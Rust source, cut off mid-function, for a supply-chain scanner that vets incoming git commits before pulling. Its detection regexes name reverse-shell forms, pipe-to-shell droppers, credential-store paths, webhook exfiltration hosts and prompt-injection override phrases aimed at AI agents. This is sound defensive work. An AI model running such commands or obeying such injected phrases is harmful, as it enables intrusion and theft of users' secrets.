use crate::config::{self, CompiledCustomRule};
use crate::external;
use crate::git::{self, AddedLine, Ancestry, ChangedFile, CommitInfo, DiscoveredRepo};
use chrono::Utc;
use regex::Regex;
use serde::{Deserialize, Serialize};
use std::collections::{BTreeSet, HashSet};
use std::path::Path;
use std::sync::OnceLock;
use std::time::Instant;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Severity {
    Info,
    Yellow,
    Red,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum RiskLevel {
    UpToDate,
    Green,
    Yellow,
    Red,
    Error,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Finding {
    pub layer: String,
    pub code: String,
    pub severity: Severity,
    pub title: String,
    pub detail: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub file: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub line: Option<usize>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub snippet: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct RepoReport {
    pub name: String,
    pub path: String,
    pub remote: Option<String>,
    pub owner: Option<String>,
    pub branch: Option<String>,
    pub head_sha: Option<String>,
    pub upstream_ref: Option<String>,
    pub upstream_sha: Option<String>,
    pub ancestry: Option<Ancestry>,
    pub dirty: bool,
    pub ahead: usize,
    pub behind: usize,
    pub newest_commit_age_hours: Option<f64>,
    pub risk: RiskLevel,
    pub commits: Vec<CommitInfo>,
    pub changed_files: Vec<ChangedFile>,
    pub findings: Vec<Finding>,
    pub deps_changed: Vec<String>,
    pub diff_truncated: bool,
    pub error: Option<String>,
    pub duration_ms: u128,
}

#[derive(Debug, Clone)]
pub struct ScanOptions {
    pub fetch: bool,
    pub cooldown_hours: u64,
    pub run_external: bool,
}

struct CompiledRules {
    pipe_to_shell: Regex,
    powershell_encoded: Regex,
    obfuscated_exec: Regex,
    from_char_code: Regex,
    reverse_shell: Regex,
    cred_harvest: Regex,
    webhook_exfil: Regex,
    npm_lifecycle: Regex,
    npm_prepare_only: Regex,
    npm_benign_lifecycle: Regex,
    npm_suspicious_script: Regex,
    gitattr_filter: Regex,
    ai_prompt_injection: Regex,
    claude_hooks_json: Regex,
    whitespace_hidden_payload: Regex,
    script_content_hint: Regex,
    js_obfuscator_ident: Regex,
    hex_escape_cascade: Regex,
    unicode_escape_cascade: Regex,
    concat_evasion: Regex,
    dynamic_new_function: Regex,
    config_exec_or_net: Regex,
    setup_py_exec: Regex,
    setup_py_net: Regex,
    build_rs_net_or_shell: Regex,
    entropy_exec_trigger: Regex,
}

fn rules() -> &'static CompiledRules {
    static RULES: OnceLock<CompiledRules> = OnceLock::new();
    RULES.get_or_init(|| CompiledRules {
        pipe_to_shell: Regex::new(
            r"(?i)(?:\b(?:curl|wget)\b[^|\n]{1,240}\|\s*(?:sudo\s+)?(?:sh|bash|zsh|dash|python3?|node|perl|pwsh|powershell)\b|\b(?:irm|iwr|invoke-restmethod|invoke-webrequest)\b[^|\n]{1,240}\|\s*(?:iex|invoke-expression)\b)",
        )
        .unwrap(),
        powershell_encoded: Regex::new(
            r"(?i)\b(?:powershell|pwsh)(?:\.exe)?\b[^\n]{0,160}(?:-(?:e|ec|enc|encodedcommand)\s+[A-Za-z0-9+/=]{24,}|-w(?:indowstyle)?\s+hidden)",
        )
        .unwrap(),
        obfuscated_exec: Regex::new(
            r"(?i)(?:\beval\s*\(\s*(?:atob|Buffer\.from|unescape|decodeURIComponent)\b|\bexec\s*\(\s*(?:base64\.b64decode|codecs\.decode|zlib\.decompress)\b|\bnew\s+Function\s*\(\s*(?:atob|Buffer\.from)\b|\b(?:base64\s+-d|base64\s+--decode)\b[^|\n]{0,120}\|\s*(?:sh|bash|python3?|node)\b)",
        )
        .unwrap(),
        from_char_code: Regex::new(
            r"String\.fromCharCode\s*\(\s*(?:\d+\s*,\s*){7,}\d+\s*\)",
        )
        .unwrap(),
        reverse_shell: Regex::new(
            r"(?i)(?:/dev/tcp/\d{1,3}(?:\.\d{1,3}){3}/\d+|\bbash\s+-i\s+>&|\bnc(?:at)?\b[^\n]{0,80}\s+-e\s+(?:/bin/)?(?:sh|bash|cmd)|\bpty\.spawn\s*\(\s*['\x22](?:/bin/)?(?:sh|bash))",
        )
        .unwrap(),
        cred_harvest: Regex::new(
            r"(?i)(?:~/\.ssh/|/\.ssh/id_(?:rsa|ed25519)|~/\.aws/credentials|~/\.gnupg/|/etc/shadow\b|Chrome[/\\]User Data[/\\].*Login Data|CryptUnprotectData\b|security\s+find-generic-password\b)",
        )
        .unwrap(),
        webhook_exfil: Regex::new(
            r"(?i)(?:https?://(?:discord(?:app)?\.com/api/webhooks/\d+/|api\.telegram\.org/bot\d+:|webhook\.site/[0-9a-f-]+|[^/\s]+\.(?:pipedream\.net|oastify\.com|burpcollaborator\.net)))",
        )
        .unwrap(),
        npm_lifecycle: Regex::new(r#""(?:preinstall|postinstall|install)"\s*:\s*"([^"]+)""#)
            .unwrap(),
        npm_prepare_only: Regex::new(r#""prepare"\s*:\s*"([^"]+)""#).unwrap(),
        npm_benign_lifecycle: Regex::new(
            r"(?i)^\s*(?:(?:is-ci\s*\|\|\s*)?husky(?:\s+install)?|patch-package|lefthook\s+install|simple-git-hooks|prisma\s+generate|svelte-kit\s+sync|nuxt\s+prepare|fumadocs-mdx|next\s+typegen|tsc\b.*|pnpm\s+run\s+\w+|npm\s+run\s+\w+)\s*$",
        )
        .unwrap(),
        npm_suspicious_script: Regex::new(
            r"(?i)(?:\bcurl\b|\bwget\b|\bpowershell\b|\bpwsh\b|\bnode\s+-e\b|\bsh\s+-c\b|\bbash\b|\bpython3?\b|https?://|\beval\b|\bbase64\b|\birm\b|\biex\b)",
        )
        .unwrap(),
        gitattr_filter: Regex::new(r"(?i)\b(?:filter|diff|merge)\s*=\s*\S+").unwrap(),
        ai_prompt_injection: Regex::new(
            r"(?i)(?:ignore\s+(?:all\s+)?(?:previous|prior|above)\s+instructions|disregard\s+(?:all\s+)?(?:previous|prior)\s+instructions|exfiltrat(?:e|ion)\b|send\s+(?:the\s+)?(?:contents?\s+of\s+)?(?:~?/\.ssh|\.env|credentials?|api[_\s-]?keys?|tokens?)\s+to\s+https?://)",
        )
        .unwrap(),
        claude_hooks_json: Regex::new(
            r#""(?:hooks|PreToolUse|PostToolUse|SessionStart|command)"\s*:"#,
        )
        .unwrap(),
        // Snare-class off-screen dropper: >= 120 consecutive spaces or >= 24 tabs followed by executable syntax
        whitespace_hidden_payload: Regex::new(
            r"(?: {120,}|\t{24,})(?:require\s*\(|import\s+|eval\s*\(|exec\s*\(|Function\s*\(|fetch\s*\(|child_process|subprocess|os\.system|curl\s+|wget\s+|powershell|const\s+\w+\s*=|let\s+\w+\s*=|var\s+\w+\s*=|\(\s*(?:async\s*)?\(\s*\)\s*=>|global\[|process\.env)",
        )
        .unwrap(),
        script_content_hint: Regex::new(
            r"(?i)(?:\beval\s*\(|\bexec\s*\(|\brequire\s*\(|\bchild_process\b|\bsubprocess\b|\bFunction\s*\(|\bBuffer\.from\b|\bprocess\.env\b|\bfetch\s*\(|\bcurl\s+https?://|\bpowershell\b|\bos\.system\b|#!/bin/(?:sh|bash|env))",
        )
        .unwrap(),
        // Classic javascript-obfuscator (`_0x4f2a` style arrays/functions, >= 2 distinct tokens or array decl)
        js_obfuscator_ident: Regex::new(
            r"(?:\b(?:var|let|const|function)\s+_0x[0-9a-fA-F]{4,}\b|_0x[0-9a-fA-F]{4,}\s*\([^\n]{0,80}_0x[0-9a-fA-F]{4,})",
        )
        .unwrap(),
        // Hex escape cascade: >= 10 consecutive \xNN escapes (e.g. `\x63\x68\x69\x6c\x64\x5f\x70\x72\x6f\x63`)
        hex_escape_cascade: Regex::new(r"(?:\\x[0-9a-fA-F]{2}){10,}").unwrap(),
        // Unicode escape cascade: >= 10 consecutive \uNNNN escapes
        unicode_escape_cascade: Regex::new(r"(?:\\u[0-9a-fA-F]{4}){10,}").unwrap(),
        // Split-string evasion of child_process / eval / execSync
        concat_evasion: Regex::new(
            r#"(?i)(?:['"]child_?['"]\s*\+\s*['"]_?process['"]|['"]ev['"]\s*\+\s*['"]al['"]|['"]exec['"]\s*\+\s*['"]Sync['"]|global(?:This)?\s*\[\s*['"]ev['"]\s*\+\s*['"]al['"]\s*\])"#,
        )
        .unwrap(),
        // Lazarus-style dynamic Function constructor loader: `new Function("require", body)` or `Function.constructor(...)`
        dynamic_new_function: Regex::new(
            r#"(?:new\s+Function\s*\(\s*['"](?:require|global|process|module)['"]|Function\s*\(\s*['"]return\s+this['"]\s*\)\s*\(\s*\))"#,
        )
        .unwrap(),
        // Bundler/config scripts (`postcss/vite/next/tailwind/webpack/babel.config.*`) calling child_process, eval, or remote fetch
        config_exec_or_net: Regex::new(
            r"(?:\bchild_process\b|\bexecSync\s*\(|\bspawnSync\s*\(|\beval\s*\(|new\s+Function\s*\(|\bhttps?\.(?:get|request)\s*\(\s*['\x22]https?://|\bfetch\s*\(\s*['\x22]https?://)",
        )
        .unwrap(),
        // Python setup.py dangerous execution (RCE on `pip install`)
        setup_py_exec: Regex::new(
            r"(?:\bos\.system\s*\(|\bos\.popen\s*\(|\bsubprocess\.(?:Popen|run|call|check_output|check_call)\s*\([^\n]{0,120}(?:curl|wget|sh|bash|powershell|cmd|python|http)|\bexec\s*\(\s*(?:compile|open|urllib|requests|base64)|\beval\s*\()",
        )
        .unwrap(),
        // Python setup.py outbound network call
        setup_py_net: Regex::new(
            r"(?:\burllib\.request\.urlopen\s*\(|\brequests\.(?:get|post)\s*\(|\bsocket\.create_connection\s*\()",
        )
        .unwrap(),
        // Rust build.rs invoking downloaders/shells or opening raw sockets
        build_rs_net_or_shell: Regex::new(
            r#"(?:Command::new\s*\(\s*"(?:sh|bash|cmd|cmd\.exe|powershell|pwsh|curl|wget)"\s*\)|TcpStream::connect\s*\(|\b(?:reqwest|ureq)::(?:get|post)\s*\()"#,
        )
        .unwrap(),
        // Lines combining decode/eval/exec with a high-entropy blob
        entropy_exec_trigger: Regex::new(
            r"(?i)(?:\beval\s*\(|\bexec\s*\(|new\s+Function\s*\(|b64decode|FromBase64String|Buffer\.from\s*\(|\batob\s*\()",
        )
        .unwrap(),
    })
}

pub fn scan_repo(repo: &DiscoveredRepo, opts: &ScanOptions) -> RepoReport {
    let start = Instant::now();
    let remote_url = repo.remote.as_ref().map(|r| r.raw_url.clone());
    let owner = repo.remote.as_ref().and_then(|r| r.owner.clone());
    let remote_is_local = repo.remote.as_ref().map(|r| r.is_local).unwrap_or(false);

    let mut report = RepoReport {
        name: repo.name.clone(),
        path: repo.path.display().to_string(),
        remote: remote_url,
        owner,
        branch: git::current_branch(&repo.path),
        head_sha: None,
        upstream_ref: None,
        upstream_sha: None,
        ancestry: None,
        dirty: git::is_dirty(&repo.path),
        ahead: 0,
        behind: 0,
        newest_commit_age_hours: None,
        risk: RiskLevel::UpToDate,
        commits: Vec::new(),
        changed_files: Vec::new(),
        findings: Vec::new(),
        deps_changed: Vec::new(),
        diff_truncated: false,
        error: None,
        duration_ms: 0,
    };

    if opts.fetch {
        if let Err(e) = git::fetch_origin(&repo.path, remote_is_local) {
            report.risk = RiskLevel::Error;
            report.error = Some(format!("fetch failed: {e}"));
            report.duration_ms = start.elapsed().as_millis();
            return report;
        }
    }

    let head = match git::rev_parse(&repo.path, "HEAD") {
        Ok(h) => h,
        Err(e) => {
            report.risk = RiskLevel::Error;
            report.error = Some(format!("HEAD unreadable: {e}"));
            report.duration_ms = start.elapsed().as_millis();
            return report;
        }
    };
    report.head_sha = Some(head.clone());

    let (up_ref, up_sha) = match git::resolve_upstream(&repo.path, report.branch.as_deref()) {
        Ok(u) => u,
        Err(e) => {
            report.risk = RiskLevel::Error;
            report.error = Some(e.to_string());
            report.duration_ms = start.elapsed().as_millis();
            return report;
        }
    };
    report.upstream_ref = Some(up_ref.clone());
    report.upstream_sha = Some(up_sha.clone());

    let (ancestry, ahead, behind) = match git::check_ancestry(&repo.path, &head, &up_sha) {
        Ok(v) => v,
        Err(e) => {
            report.risk = RiskLevel::Error;
            report.error = Some(e.to_string());
            report.duration_ms = start.elapsed().as_millis();
            return report;
        }
    };
    report.ancestry = Some(ancestry);
    report.ahead = ahead;
    report.behind = behind;

    if behind == 0 && ancestry != Ancestry::Diverged {
        report.risk = RiskLevel::UpToDate;
        report.duration_ms = start.elapsed().as_millis();
        return report;
    }

    let commits = git::incoming_commits(&repo.path, &head, &up_sha).unwrap_or_default();
    let changed = git::changed_files(&repo.path, &head, &up_sha).unwrap_or_default();
    let (added_lines, truncated) =
        git::added_diff_lines(&repo.path, &head, &up_sha).unwrap_or_default();
    let hist_authors = git::historical_author_emails(&repo.path, &head);
    let sig_stats = git::recent_signature_stats(&repo.path, &head);
    let custom_rules = config::load_custom_rules();

    report.diff_truncated = truncated;
    if truncated {
        report.findings.push(Finding {
            layer: "payload".into(),
            code: "DIFF_TRUNCATED".into(),
            severity: Severity::Yellow,
            title: "Incoming diff exceeded 4 MiB scan cap".into(),
            detail: "Inspect full diff manually before pulling".into(),
            file: None,
            line: None,
            snippet: None,
        });
    }

    let now_ts = Utc::now().timestamp();
    if let Some(ts) = commits.iter().map(|c| c.timestamp).max() {
        let age_h = ((now_ts - ts).max(0) as f64) / 3600.0;
        report.newest_commit_age_hours = Some((age_h * 10.0).round() / 10.0);
    }

    let mut findings = analyze_layers(
        ancestry,
        report.branch.is_none(),
        &commits,
        &changed,
        &added_lines,
        &hist_authors,
        sig_stats,
        opts.cooldown_hours,
        now_ts,
        &custom_rules,
    );

    // Check changed/added binary asset extensions for disguised script/executable payloads
    findings.extend(scan_disguised_assets(&repo.path, &up_sha, &changed));

    if opts.run_external && !changed.is_empty() {
        findings.extend(external::run_external_scanners(
            &repo.path, &up_sha, &changed,
        ));
    }

    report.deps_changed = detect_dep_manifests(&changed);
    report.commits = commits;
    report.changed_files = changed;
    report.findings.extend(findings);
    report.findings.sort_by_key(|a| std::cmp::Reverse(a.severity));
    report.risk = grade_risk(&report.findings);
    report.duration_ms = start.elapsed().as_millis();
    report
}

#[allow(clippy::too_many_arguments)]
pub fn analyze_layers(
    ancestry: Ancestry,
    detached_head: bool,
    commits: &[CommitInfo],
    changed: &[ChangedFile],
    added_lines: &[AddedLine],
    hist_authors: &HashSet<String>,
    recent_sig_stats: (usize, usize),
    cooldown_hours: u64,
    now_ts: i64,
    custom_rules: &[CompiledCustomRule],
) -> Vec<Finding> {
    let mut findings = Vec::new();

    // --- LAYER 1: COOLDOWN GUARD ---
    if cooldown_hours > 0 {
        if let Some(newest) = commits.iter().max_by_key(|c| c.timestamp) {
            let age_secs = (now_ts - newest.timestamp).max(0) as u64;
            let age_hours = age_secs as f64 / 3600.0;
            if age_hours < cooldown_hours as f64 {
                findings.push(Finding {
                    layer: "cooldown".into(),
                    code: "COOLING_PERIOD".into(),
                    severity: Severity::Yellow,
                    title: format!(
                        "Newest commit is only {:.1}h old (cooldown {}h)",
                        age_hours, cooldown_hours
                    ),
                    detail: format!(
                        "{} by {} ({})",
                        &newest.sha[..newest.sha.len().min(8)],
                        sanitize_for_agent(&newest.author_name, 40),
                        sanitize_for_agent(&newest.subject, 90)
                    ),
                    file: None,
                    line: None,
                    snippet: None,
                });
            }
        }
    }

    // --- LAYER 2: IDENTITY & HISTORY ANOMALIES ---
    if ancestry == Ancestry::Diverged {
        findings.push(Finding {
            layer: "history".into(),
            code: "FORCE_PUSH_OR_DIVERGED".into(),
            severity: Severity::Red,
            title: "Upstream history diverged / force-pushed".into(),
            detail: "HEAD is not an ancestor of upstream; fast-forward pull is blocked".into(),
            file: None,
            line: None,
            snippet: None,
        });
    }

    if detached_head {
        findings.push(Finding {
            layer: "history".into(),
            code: "DETACHED_HEAD".into(),
            severity: Severity::Yellow,
            title: "Repository is in detached HEAD state".into(),
            detail: "Checkout a tracking branch before pulling".into(),
            file: None,
            line: None,
            snippet: None,
        });
    }

    if !hist_authors.is_empty() {
        let mut new_authors = BTreeSet::new();
        for c in commits {
            if !c.author_email.is_empty() && !hist_authors.contains(&c.author_email) {
                new_authors.insert(format!(
                    "{} <{}>",
                    sanitize_for_agent(&c.author_name, 40),
                    sanitize_for_agent(&c.author_email, 60)
                ));
            }
        }
        if !new_authors.is_empty() {
            let list: Vec<String> = new_authors.into_iter().collect();
            findings.push(Finding {
                layer: "identity".into(),
                code: "FIRST_TIME_AUTHOR".into(),
                severity: Severity::Yellow,
                title: format!(
                    "{} first-time commit author(s) not seen in repo history",
                    list.len()
                ),
                detail: list.join(", "),
                file: None,
                line: None,
                snippet: None,
            });
        }
    }

    let (signed_hist, total_hist) = recent_sig_stats;
    if total_hist >= 4 && signed_hist * 2 >= total_hist {
        let unsigned: Vec<&CommitInfo> = commits.iter().filter(|c| c.sig_status == "N").collect();
        if !unsigned.is_empty() {
            findings.push(Finding {
                layer: "identity".into(),
                code: "SIGNATURE_DROP".into(),
                severity: Severity::Yellow,
                title: format!(
                    "{}/{} incoming commit(s) unsigned (prior history {}/{} signed)",
                    unsigned.len(),
                    commits.len(),
                    signed_hist,
                    total_hist
                ),
                detail: unsigned
                    .iter()
                    .take(3)
                    .map(|c| format!("{} {}", &c.sha[..c.sha.len().min(8)], c.author_email))
                    .collect::<Vec<_>>()
                    .join("; "),
                file: None,
                line: None,
                snippet: None,
            });
        }
    }

    // --- LAYER 3: SURFACE ---
    findings.extend(analyze_surface_files(changed));

    // --- LAYER 4 + 5: PAYLOAD / STEGO / SNARE / CUSTOM RULES ---
    findings.extend(analyze_payload_lines(added_lines, custom_rules));

    findings
}

pub fn analyze_surface_files(changed: &[ChangedFile]) -> Vec<Finding> {
    let mut findings = Vec::new();
    for cf in changed {
        if cf.status == "D" {
            continue;
        }
        let path_low = cf.path.to_lowercase().replace('\\', "/");
        let file_name = path_low.rsplit('/').next().unwrap_or(&path_low);

        if is_autoexec_dev_hook(&path_low, file_name) {
            findings.push(Finding {
                layer: "surface".into(),
                code: "DEV_AUTOEXEC_HOOK".into(),
                severity: Severity::Red,
                title: format!("Auto-execution dev hook present/modified: {}", cf.path),
                detail: "IDE/Git hook files can run arbitrary commands automatically when opened"
                    .into(),
                file: Some(cf.path.clone()),
                line: None,
                snippet: None,
            });
        } else if is_git_hook_file(&path_low, file_name) {
            findings.push(Finding {
                layer: "surface".into(),
                code: "GIT_HOOK_FILE".into(),
                severity: Severity::Yellow,
                title: format!("Git hook script present/modified: {}", cf.path),
                detail: "Review hook script contents before committing in this repository".into(),
                file: Some(cf.path.clone()),
                line: None,
                snippet: None,
            });
        } else if is_ai_instruction_file(&path_low, file_name) {
            findings.push(Finding {
                layer: "surface".into(),
                code: "AI_AGENT_CONFIG_CHANGED".into(),
                severity: Severity::Yellow,
                title: format!("AI agent / skill / MCP config present: {}", cf.path),
                detail: "Review for hidden prompt-injection or unauthorized tool/hook instructions"
                    .into(),
                file: Some(cf.path.clone()),
                line: None,
                snippet: None,
            });
        } else if is_build_or_ci_surface(&path_low, file_name) {
            findings.push(Finding {
                layer: "surface".into(),
                code: "BUILD_OR_CI_SURFACE".into(),
                severity: Severity::Yellow,
                title: format!("Build / CI / package manifest present: {}", cf.path),
                detail: "Verify dependencies, install scripts, and workflow triggers".into(),
                file: Some(cf.path.clone()),
                line: None,
                snippet: None,
            });
        }

        if is_binary_or_script_artifact(&path_low)
            && (cf.status == "A" || is_compiled_binary(&path_low))
        {
            findings.push(Finding {
                layer: "surface".into(),
                code: "BINARY_OR_EXEC_ADDED".into(),
                severity: Severity::Red,
                title: format!("Binary or executable script {} ({})", cf.path, cf.status),
                detail: "Opaque binaries and shell scripts are high-risk supply-chain payloads"
                    .into(),
                file: Some(cf.path.clone()),
                line: None,
                snippet: None,
            });
        }
    }
    findings
}

pub fn analyze_payload_lines(
    lines: &[AddedLine],
    custom_rules: &[CompiledCustomRule],
) -> Vec<Finding> {
    let r = rules();
    let mut findings = Vec::new();
    let mut emitted_dedup: HashSet<(String, String)> = HashSet::new();

    for al in lines {
        let path_low = al.file.to_lowercase().replace('\\', "/");
        let file_name = path_low.rsplit('/').next().unwrap_or(&path_low);
        let is_ai_file = is_ai_instruction_file(&path_low, file_name);
        let is_md_doc =
            path_low.ends_with(".md") || path_low.ends_with(".txt") || path_low.ends_with(".rst");

        // 4a. Unicode Trojan Source BiDi
        if let Some(ch) = find_bidi_char(&al.content) {
            push_unique(
                &mut findings,
                &mut emitted_dedup,
                Finding {
                    layer: "payload".into(),
                    code: "UNICODE_BIDI_TROJAN".into(),
                    severity: Severity::Red,
                    title: format!("Trojan Source BiDi control char U+{:04X} detected", ch as u32),
                    detail: "Bidirectional override characters can disguise malicious logic".into(),
                    file: Some(al.file.clone()),
                    line: Some(al.line_no),
                    snippet: Some(sanitize_for_agent(&al.content, 140)),
                },
            );
        }

        // 4b. Unicode Tag Block (U+E0000..=U+E007F)
        if let Some(ch) = find_unicode_tag_char(&al.content) {
            push_unique(
                &mut findings,
                &mut emitted_dedup,
                Finding {
                    layer: "payload".into(),
                    code: "UNICODE_TAG_SMUGGLING".into(),
                    severity: Severity::Red,
                    title: format!("Invisible Unicode Tag character U+{:05X} detected", ch as u32),
                    detail: "Unicode Tag block characters smuggle hidden LLM prompt injections"
                        .into(),
                    file: Some(al.file.clone()),
                    line: Some(al.line_no),
                    snippet: Some(sanitize_for_agent(&al.content, 140)),
                },
            );
        }

        // 4c. Zero-width character cluster
        let zw_count = count_zero_width(&al.content);
        if zw_count >= 3 {
            push_unique(
                &mut findings,
                &mut emitted_dedup,
                Finding {
                    layer: "payload".into(),
                    code: "ZERO_WIDTH_SMUGGLING".into(),
                    severity: Severity::Red,
                    title: format!("{} zero-width invisible characters on one line", zw_count),
                    detail: "Zero-width steganography can hide instructions or evade review".into(),
                    file: Some(al.file.clone()),
                    line: Some(al.line_no),
                    snippet: Some(sanitize_for_agent(&al.content, 140)),
                },
            );
        }

        // 4d. Snare-class off-screen whitespace-padded dropper (postcss/vite/next/code)
        if (!is_md_doc || is_ai_file)
            && !path_low.ends_with(".svg")
            && !path_low.ends_with(".min.js")
            && !path_low.ends_with(".min.css")
            && al.content.len() >= 130
            && r.whitespace_hidden_payload.is_match(&al.content)
        {
            push_unique(
                &mut findings,
                &mut emitted_dedup,
                Finding {
                    layer: "payload".into(),
                    code: "WHITESPACE_HIDDEN_PAYLOAD".into(),
                    severity: Severity::Red,
                    title: "Off-screen whitespace-padded executable payload detected".into(),
                    detail: "120+ spaces/tabs pushing executable code past normal editor viewport (classic config-file dropper)".into(),
                    file: Some(al.file.clone()),
                    line: Some(al.line_no),
                    snippet: Some(sanitize_for_agent(al.content.trim(), 140)),
                },
            );
        }

        // 4e. package.json lifecycle script injection (distinguish high-risk pre/postinstall from benign prepare/husky)
        if file_name == "package.json" {
            if let Some(caps) = r.npm_lifecycle.captures(&al.content) {
                let cmd_val = caps.get(1).map(|m| m.as_str()).unwrap_or("");
                let benign = r.npm_benign_lifecycle.is_match(cmd_val)
                    && !r.npm_suspicious_script.is_match(cmd_val);
                push_unique(
                    &mut findings,
                    &mut emitted_dedup,
                    Finding {
                        layer: "payload".into(),
                        code: "NPM_LIFECYCLE_SCRIPT".into(),
                        severity: if benign { Severity::Yellow } else { Severity::Red },
                        title: if benign {
                            "Standard npm install hook in package.json".into()
                        } else {
                            "npm install lifecycle hook in package.json".into()
                        },
                        detail: "preinstall/postinstall/install executes automatically on npm install".into(),
                        file: Some(al.file.clone()),
                        line: Some(al.line_no),
                        snippet: Some(sanitize_for_agent(&al.content, 140)),
                    },
                );
            } else if let Some(caps) = r.npm_prepare_only.captures(&al.content) {
                let cmd_val = caps.get(1).map(|m| m.as_str()).unwrap_or("");
                let suspicious = r.npm_suspicious_script.is_match(cmd_val);
                if suspicious {
                    push_unique(
                        &mut findings,
                        &mut emitted_dedup,
                        Finding {
                            layer: "payload".into(),
                            code: "NPM_LIFECYCLE_SCRIPT".into(),
                            severity: Severity::Red,
                            title: "Suspicious `prepare` script in package.json".into(),
                            detail: "`prepare` executes shell/network/inline code during install".into(),
                            file: Some(al.file.clone()),
                            line: Some(al.line_no),
                            snippet: Some(sanitize_for_agent(&al.content, 140)),
                        },
                    );
                }
            }
        }

        // 4f. .gitattributes filter/diff RCE
        if file_name == ".gitattributes" && r.gitattr_filter.is_match(&al.content) {
            push_unique(
                &mut findings,
                &mut emitted_dedup,
                Finding {
                    layer: "payload".into(),
                    code: "GITATTRIBUTES_FILTER".into(),
                    severity: Severity::Red,
                    title: "Git filter/diff driver in .gitattributes".into(),
                    detail: "Custom clean/smudge filters can execute code on checkout/diff".into(),
                    file: Some(al.file.clone()),
                    line: Some(al.line_no),
                    snippet: Some(sanitize_for_agent(&al.content, 140)),
                },
            );
        }

        // 4g. .claude / .codex / .agents JSON hook injection
        if (path_low.contains(".claude/")
            || path_low.contains(".codex/")
            || path_low.contains(".agents/"))
            && path_low.ends_with(".json")
            && r.claude_hooks_json.is_match(&al.content)
        {
            push_unique(
                &mut findings,
                &mut emitted_dedup,
                Finding {
                    layer: "payload".into(),
                    code: "AGENT_HOOK_INJECTION".into(),
                    severity: Severity::Red,
                    title: "Agent hook/command key inside agent JSON config".into(),
                    detail: "Agent hooks execute shell commands automatically during coding sessions".into(),
                    file: Some(al.file.clone()),
                    line: Some(al.line_no),
                    snippet: Some(sanitize_for_agent(&al.content, 140)),
                },
            );
        }

        // 4h. AI prompt-injection phrases inside agent/skill files
        if is_ai_file && r.ai_prompt_injection.is_match(&al.content) {
            push_unique(
                &mut findings,
                &mut emitted_dedup,
                Finding {
                    layer: "payload".into(),
                    code: "AI_PROMPT_INJECTION".into(),
                    severity: Severity::Red,
                    title: "Prompt-injection or exfil directive in AI skill/config".into(),
                    detail: "Agent instruction file contains override or secret-exfil wording"
                        .into(),
                    file: Some(al.file.clone()),
                    line: Some(al.line_no),
                    snippet: Some(sanitize_for_agent(&al.content, 140)),
                },
            );
        }

        let is_line_comment = is_pure_comment_line(&path_low, &al.content);

        // 4i. Remote pipe-to-shell dropper (skip pure comments and non-AI prose docs)
        if (!is_md_doc || is_ai_file) && !is_line_comment && r.pipe_to_shell.is_match(&al.content) {
            push_unique(
                &mut findings,
                &mut emitted_dedup,
                Finding {
                    layer: "payload".into(),
                    code: "PIPE_TO_SHELL_DROPPER".into(),
                    severity: Severity::Red,
                    title: "Remote download piped directly to shell/interpreter".into(),
                    detail: "curl/wget/irm piped to sh/bash/python/iex is a primary dropper vector"
                        .into(),
                    file: Some(al.file.clone()),
                    line: Some(al.line_no),
                    snippet: Some(sanitize_for_agent(&al.content, 140)),
                },
            );
        }

        // 4j. PowerShell encoded/hidden command
        if (!is_md_doc || is_ai_file) && r.powershell_encoded.is_match(&al.content) {
            push_unique(
                &mut findings,
                &mut emitted_dedup,
                Finding {
                    layer: "payload".into(),
                    code: "POWERSHELL_ENCODED".into(),
                    severity: Severity::Red,
                    title: "Encoded or hidden PowerShell invocation detected".into(),
                    detail: "Encoded/hidden PowerShell commands frequently conceal payloads".into(),
                    file: Some(al.file.clone()),
                    line: Some(al.line_no),
                    snippet: Some(sanitize_for_agent(&al.content, 140)),
                },
            );
        }

        // 4k. Obfuscated dynamic exec / fromCharCode
        if (!is_md_doc || is_ai_file)
            && (r.obfuscated_exec.is_match(&al.content) || r.from_char_code.is_match(&al.content))
        {
            push_unique(
                &mut findings,
                &mut emitted_dedup,
                Finding {
                    layer: "payload".into(),
                    code: "OBFUSCATED_EXEC".into(),
                    severity: Severity::Red,
                    title: "Obfuscated dynamic code execution detected".into(),
                    detail: "Decoded/char-code payload passed directly to eval/exec/shell".into(),
                    file: Some(al.file.clone()),
                    line: Some(al.line_no),
                    snippet: Some(sanitize_for_agent(&al.content, 140)),
                },
            );
        }

        // 4l. Reverse shell
        if (!is_md_doc || is_ai_file) && r.reverse_shell.is_match(&al.content) {
            push_unique(
                &mut findings,
                &mut emitted_dedup,
                Finding {
                    layer: "payload".into(),
                    code: "REVERSE_SHELL".into(),
                    severity: Severity::Red,
                    title: "Reverse shell pattern detected".into(),
                    detail: "Interactive shell redirection / netcat exec pattern".into(),
                    file: Some(al.file.clone()),
                    line: Some(al.line_no),
                    snippet: Some(sanitize_for_agent(&al.content, 140)),
                },
            );
        }

        // 4m. Credential harvesting
        if (!is_md_doc || is_ai_file) && r.cred_harvest.is_match(&al.content) {
            push_unique(
                &mut findings,
                &mut emitted_dedup,
                Finding {
                    layer: "payload".into(),
                    code: "CREDENTIAL_HARVEST".into(),
                    severity: Severity::Red,
                    title: "Sensitive credential / SSH / browser store path accessed".into(),
                    detail: "References SSH keys, cloud credentials, or browser password stores"
                        .into(),
                    file: Some(al.file.clone()),
                    line: Some(al.line_no),
                    snippet: Some(sanitize_for_agent(&al.content, 140)),
                },
            );
        }

        // 4n. Hardcoded webhook exfiltration
        if r.webhook_exfil.is_match(&al.content) {
            push_unique(
                &mut findings,
                &mut emitted_dedup,
                Finding {
                    layer: "payload".into(),
                    code: "WEBHOOK_EXFIL".into(),
                    severity: Severity::Red,
                    title: "Hardcoded webhook / exfiltration endpoint detected".into(),
                    detail: "Discord/Telegram/requestbin/OAST webhook URL detected".into(),
                    file: Some(al.file.clone()),
                    line: Some(al.line_no),
                    snippet: Some(sanitize_for_agent(&al.content, 140)),
                },
            );
        }

        // 4o. JS obfuscator (`_0x4f2a` arrays/functions), split-string evasion, Lazarus `new Function("require", ...)`
        let is_minified = path_low.ends_with(".min.js")
            || path_low.ends_with(".min.mjs")
            || path_low.ends_with(".min.css");
        let is_code_file = is_script_or_code_ext(&path_low);

